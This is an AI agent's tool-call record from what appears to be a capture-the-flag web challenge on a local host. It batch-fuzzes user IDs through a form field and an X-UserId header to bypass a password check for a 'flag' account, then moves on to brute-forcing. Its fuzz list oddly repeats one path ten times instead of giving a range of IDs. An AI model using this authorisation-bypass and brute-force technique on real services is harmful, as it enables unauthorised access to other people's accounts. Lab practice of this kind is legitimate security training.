# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对flag用户ID 10052附近范围进行批量Fuzz以绕过密码校验

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 通过响应长度差异识别有效越权点","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32784","body":"username=flag\u0026password=test\u0026user_id={{PATH}}","concurrent":5,"exclude-size":"1291","headers":"X-UserId: {{PATH}}\nContent-Type: application/x-www-form-urlencoded","method":"POST","paths":"/password/flag\n/password/flag\n/password/flag\n/password/flag\n/password/flag\n/password/flag\n/password/flag\n/password/flag\n/password/flag\n/password/flag","redirect-times":0,"timeout":10},"human_readable_thought":"对flag用户ID 10052附近范围进行批量Fuzz以绕过密码校验","identifier":"idor_fuzz_user_id_range","next_movements":[{"id":"flag_password_brute","op":"doing"}]}
```

